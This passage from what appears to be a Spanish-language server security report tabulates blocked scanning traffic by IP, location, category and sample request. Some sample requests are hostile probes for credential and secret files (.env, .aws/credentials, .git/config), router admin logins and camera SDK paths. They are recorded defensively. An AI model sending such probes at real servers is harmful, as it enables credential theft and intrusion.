| 28 | The Netherlands (Amsterdam) | `94.102.49.190` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 03:31:53` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 29 | United States (Ann Arbor) | `66.132.224.235` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 16:56:42` | 5 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 30 | United States (Ann Arbor) | `66.132.172.176` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-17 14:48:46` | 5 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 31 | South Africa (Johannesburg) | `20.87.218.237` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-17 23:15:24` | 4 | `GET /wp-content/plugins/hellopress/wp_fileman...` | Bloqueado (`DROP` + `444`) |
| 32 | Bulgaria (Sopot) | `79.124.49.130` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-17 18:15:09` | 4 | `\x12\x01\x00/\x00\x00\x01\x00\x00\x00\x1A\x00...` | Bloqueado (`DROP` + `444`) |
| 33 | United States (North Bergen) | `159.89.236.25` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 16:54:04` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 34 | Germany (Hauzenberg) | `94.183.174.99` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-17 15:53:20` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 35 | Norway (Oslo) | `185.12.59.118` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-17 14:31:27` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 36 | The Netherlands (Amsterdam) | `45.227.255.157` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-17 10:21:09` | 4 | `GET /login.cgi HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 37 | United States (North Bergen) | `67.207.95.117` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 09:48:39` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 38 | Kazakhstan (Almaty) | `185.136.15.2` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-17 07:09:17` | 4 | `GET /RDWeb HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 39 | Belgium (Brussels) | `207.175.103.117` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 06:34:30` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 40 | Belgium (Brussels) | `35.210.140.181` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-17 05:47:19` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 41 | United States (Fremont) | `45.79.115.134` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 05:37:48` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 42 | Belgium (Brussels) | `35.206.146.231` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-17 05:22:24` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 43 | Belgium (Brussels) | `35.210.39.113` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-17 05:09:20` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 44 | Singapore (Singapore) | `150.109.6.224` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 04:26:20` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 45 | The Netherlands (Eygelshoven) | `45.144.212.158` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-17 04:02:25` | 4 | `GET /.env HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 46 | United States (Las Vegas) | `71.6.134.237` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-17 02:28:57` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 47 | United States (Columbus) | `3.129.187.38` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 22:36:35` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 48 | United States (Minkler) | `47.77.230.166` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 20:38:54` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 49 | United States (Minkler) | `47.89.192.3` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 16:02:13` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 50 | The Netherlands (Amsterdam) | `45.148.10.120` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-17 15:30:27` | 3 | `GET /.aws/credentials HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 51 | Hong Kong (Mong Kok) | `103.151.172.73` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-17 06:38:14` | 3 | `POST /v1/user/register HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 52 | Belgium (Brussels) | `35.210.13.57` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-17 05:54:26` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 53 | United States (Santa Clara) | `142.93.25.197` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-17 04:57:29` | 3 | `GET /wp-login.php HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 54 | United States (Los Angeles) | `23.165.184.148` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 03:42:42` | 3 | `HEAD / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 55 | China (Shenyang) | `113.224.132.49` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 02:18:56` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 56 | United States (Santa Clara) | `198.235.24.143` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-17 23:39:55` | 2 | `\x16\x03\x01\x00\xCA\x01\x00\x00\xC6\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 57 | Canada (Toronto) | `68.183.193.242` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 23:04:47` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 58 | Argentina (Buenos Aires) | `43.229.11.53` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:04:13` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 59 | Romania (Curtea de Argeş) | `188.213.1.39` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 21:58:59` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 60 | The Netherlands (Eygelshoven) | `45.74.28.192` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 21:56:47` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 61 | United States (North Charleston) | `34.138.201.240` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-17 21:34:28` | 2 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 62 | Spain (Madrid) | `185.49.170.196` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 20:51:17` | 2 | `GET /metodologia.html HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 63 | China (Changsha) | `120.228.37.24` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 20:14:49` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 64 | China (Zhengzhou) | `222.142.106.32` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 20:14:46` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 65 | Poland (Warsaw) | `162.158.172.41` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-17 18:30:04` | 2 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 66 | Germany (Frankfurt am Main) | `47.245.135.194` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 16:47:38` | 2 | `\x16\x03\x01\x00\xEE\x01\x00\x00\xEA\x03\x03I...` | Bloqueado (`DROP` + `444`) |
| 67 | Spain (Badajoz) | `178.139.239.234` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 14:40:43` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 68 | The Netherlands (Eygelshoven) | `45.74.28.171` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 13:51:07` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 69 | United States (Council Bluffs) | `136.71.5.151` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 13:32:54` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 70 | United States (Henrico) | `47.253.116.19` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 11:50:46` | 2 | `POST /dns-query HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 71 | United States (Cedar Knolls) | `50.116.49.221` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-17 08:52:22` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 72 | The Netherlands (Utrecht) | `89.248.172.11` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-17 08:12:39` | 2 | `\x16\x03\x02\x01o\x01\x00\x01k\x03\x02RH\xC5\...` | Bloqueado (`DROP` + `444`) |
| 73 | The Netherlands (Amsterdam) | `92.118.39.181` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-17 07:55:32` | 2 | `PROPFIND / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 74 | United States (Los Angeles) | `172.236.228.229` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-17 07:45:47` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 75 | United States (Los Angeles) | `172.236.228.218` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-17 07:17:02` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 76 | Belgium (Brussels) | `35.210.204.44` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-17 06:06:34` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 77 | United States (Pleasanton) | `65.49.1.122` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-17 06:05:32` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 78 | The Netherlands (Eygelshoven) | `45.74.28.203` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 05:44:54` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 79 | United States (Las Vegas) | `144.172.105.40` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-17 05:04:48` | 2 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 80 | China (Guancheng) | `39.149.191.232` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 04:26:43` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 81 | United States (Kansas City) | `201.79.43.222` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-17 03:04:57` | 2 | `GET /SDK/webLanguage HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 82 | United States (Buffalo) | `192.227.134.52` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-17 02:12:36` | 2 | `GET http://azenv.net/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 83 | Canada (Québec) | `51.79.78.22` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 02:00:00` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 84 | United States (Cedar Knolls) | `198.74.56.66` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 01:40:38` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 85 | United States (Sterling) | `149.19.252.219` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 01:40:16` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 86 | United States (Newark) | `119.13.215.40` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 01:40:16` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 87 | The Netherlands (Amsterdam) | `157.245.69.67` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 01:31:58` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 88 | United States (Richardson) | `66.228.53.4` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 00:23:19` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 89 | United States (Santa Clara) | `198.235.24.251` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-17 00:14:02` | 2 | `\x16\x03\x01\x00\xCA\x01\x00\x00\xC6\x03\x03,...` | Bloqueado (`DROP` + `444`) |
| 90 | United Kingdom (London) | `216.226.76.30` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 00:01:19` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 91 | United States (Chicago) | `45.156.129.195` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 23:52:53` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 92 | United States (Columbus) | `3.130.168.2` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 23:51:11` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 93 | Belgium (Brussels) | `104.155.66.115` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:40:32` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 94 | United States (Phoenix) | `20.150.194.95` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-17 22:38:18` | 1 | `MGLNDD_89.141.78.55_80` | Bloqueado (`DROP` + `444`) |
| 95 | United States (Ashburn) | `54.175.155.91` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:16:00` | 1 | `GET /robots.txt HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 96 | United States (Ashburn) | `3.95.202.243` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:15:44` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 97 | United States (Ashburn) | `54.164.57.39` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:13:28` | 1 | `GET /favicon.ico HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 98 | United States (Ashburn) | `23.23.2.138` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:09:22` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 99 | Sweden (Stockholm) | `38.225.3.32` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:07:41` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 100 | Switzerland (Zurich) | `191.96.170.132` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:07:41` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 101 | United States (Los Angeles) | `91.198.95.222` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:07:41` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 102 | France (Paris) | `193.168.222.58` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:07:40` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 103 | Croatia (Zagreb) | `82.23.221.240` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:07:40` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 104 | Latvia (Riga) | `45.131.101.196` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:07:40` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 105 | Switzerland (Zurich) | `191.101.121.249` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:07:40` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 106 | United States (New York) | `154.6.121.166` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:07:40` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 107 | United States (New York) | `154.6.87.173` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:07:40` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 108 | France (Paris) | `185.101.254.6` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:07:40` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 109 | Italy (Ravenna) | `89.43.34.241` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:07:39` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 110 | The Netherlands (Amsterdam) | `145.223.53.39` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:07:39` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 111 | United States (Ashburn) | `31.59.18.92` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:04:15` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 112 | United States (Reston) | `136.0.120.204` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:04:14` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 113 | Canada (Montreal) | `31.57.42.101` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:04:13` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 114 | Brazil (Rio de Janeiro) | `23.26.154.66` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:04:13` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 115 | Poland (Warsaw) | `92.113.115.195` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:04:12` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 116 | Czechia (Prague) | `92.112.235.56` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:04:12` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 117 | United Kingdom (London) | `185.236.95.205` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:04:12` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 118 | The Netherlands (Amsterdam) | `185.101.252.116` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:04:12` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 119 | United States (New York) | `154.6.23.122` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:04:12` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 120 | United States (New York) | `213.169.211.72` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:04:12` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 121 | United States (Miami) | `142.111.113.48` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:01:05` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 122 | Türkiye (Istanbul) | `64.51.234.234` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:01:03` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 123 | United States (New York) | `217.117.166.66` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 22:01:03` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 124 | Costa Rica (San José) | `82.23.227.145` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 21:59:01` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 125 | United States (Fort Worth) | `154.9.201.56` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 21:59:01` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 126 | United States (New York) | `216.173.76.41` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 21:58:59` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 127 | United Kingdom (London) | `31.59.33.244` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 21:58:57` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 128 | Finland (Helsinki) | `103.101.90.90` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 21:58:57` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 129 | Serbia (Belgrade) | `82.25.247.167` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 21:58:56` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 130 | United States (New York) | `213.169.231.19` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 21:58:56` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 131 | Netherlands (Amsterdam) | `40.113.118.83` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 21:50:48` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 132 | United States (New York City) | `104.253.228.11` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 20:47:54` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 133 | United States (Chicago) | `45.156.129.190` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 20:45:20` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 134 | China (Guancheng) | `123.163.62.229` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 20:15:04` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 135 | United States (Santa Clara) | `147.185.133.30` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 20:09:18` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 136 | Hong Kong (Hong Kong) | `119.28.177.175` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 19:36:51` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 137 | Indonesia (Jakarta) | `43.165.198.5` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 19:30:26` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 138 | United States (San Antonio) | `52.248.43.121` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 19:22:26` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 139 | China (Shenzhen) | `94.231.206.133` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 19:12:27` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 140 | United Kingdom (Slough) | `46.101.45.41` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 19:08:52` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 141 | United States (Santa Clara) | `205.210.31.32` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 18:54:26` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 142 | United Arab Emirates (Abu Dhabi) | `151.245.151.208` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 18:31:37` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 143 | Germany (Frankfurt am Main) | `164.90.224.68` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 18:21:35` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 144 | United Kingdom (London) | `185.218.100.133` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 18:12:29` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 145 | United Arab Emirates (Abu Dhabi) | `151.245.151.57` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 17:26:33` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 146 | United States (Dallas) | `109.105.210.8` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 17:14:14` | 1 | `GET /api/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 147 | United States (Dallas) | `109.105.210.9` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 17:14:10` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 148 | The Netherlands (Eygelshoven) | `204.76.203.53` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-17 16:19:05` | 1 | `CONNECT api.ipinfo.io:443 HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 149 | The Netherlands (Eygelshoven) | `204.76.203.43` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-17 16:19:04` | 1 | `CONNECT icanhazip.com:443 HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 150 | Russia (St Petersburg) | `31.184.195.248` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 15:33:24` | 1 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 151 | Pakistan (Kot Lakhpat) | `223.123.73.137` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-17 15:09:40` | 1 | `GET /boaform/admin/formLogin?username=admin&p...` | Bloqueado (`DROP` + `444`) |
| 152 | United States (North Bergen) | `165.22.191.133` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 14:47:43` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 153 | United States (Des Moines) | `20.80.99.34` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-17 14:44:39` | 1 | `GET /developmentserver/metadatauploader HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 154 | Brazil (São Paulo) | `43.157.179.227` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 13:27:16` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 155 | Germany (Frankfurt am Main) | `69.5.169.218` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-17 13:26:57` | 1 | `<policy-file-request/>\x00` | Bloqueado (`DROP` + `444`) |
| 156 | Germany (Frankfurt am Main) | `194.88.98.121` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 13:26:57` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 157 | Germany (Frankfurt am Main) | `69.5.169.140` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 13:26:57` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 158 | Germany (Frankfurt am Main) | `194.88.98.125` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 13:26:57` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 159 | United States (Santa Clara) | `43.153.113.127` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 13:24:56` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 160 | United States (San Antonio) | `40.80.204.65` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 13:09:32` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
